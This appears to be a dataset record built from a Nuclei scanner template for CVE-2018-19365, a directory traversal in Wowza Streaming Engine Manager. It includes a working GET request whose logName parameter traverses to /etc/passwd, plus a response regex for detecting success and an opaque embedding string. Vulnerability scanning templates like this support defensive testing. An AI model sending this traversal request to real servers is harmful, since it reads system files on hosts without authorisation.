# Slot: ead7d4b1cda6c00c
## Domain
security/nuclei/critical

## Invariant
Wowza Streaming Engine Manager 4.7.4.01 - Directory Traversal

## Context
tags: cve2018, cve, wowza, lfi, vkev, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2018/CVE-2018-19365.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/enginemanager/server/logs/download?logType=error&logName=../../../../../../../../etc/passwd&logSource=engine']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
5PcBBhLy9wf7BAnpFg79CfkPCfYQ/RTn7w4EBPTO++72BwD39Qvt/RId5QIB7QUJAP77/f0PAPYZCPYJA/PUBw8HBeb3BOz7AREVCAb+/Pv37wbxDAgGGBr78PckBvH/Eef9f/wC+vsMDOb5AQYLARrl/P72BvEI9vsZ+wkIFCIEDAEI6QAJDATvEv/1/gLp/xDrAAXzARPwCvT9BBDvFf7x/iUC2vcQ+PP1B/f8+PXvG/YWAP/zDQn99PX6BevxA/waCwAHBu0zDfwQ0fPm0wcL9PwJB/EQ+hULCvgG7pb97vzn7P7/AA4HGPXgB/4Y9/EY9+/u6g4BNQAL7RgWC+gD9fwJBPz1AvzfDAEG7g78AxEMGRT2/wAK8wkDAvwFAwX3K+vwBfQB/wf3+wgB/AIK//4T/f0QDvz47vYJ/rEDFAzq+Qjw9/v5/PX6CxEgDRAH7AA+Cf4J7goAAOkFIQIMCQoLBfX+DPYK/fQNAPX9BgHwDg8X/u/2BA/uEAfo

## Metadata
- source: marked
- severity: critical
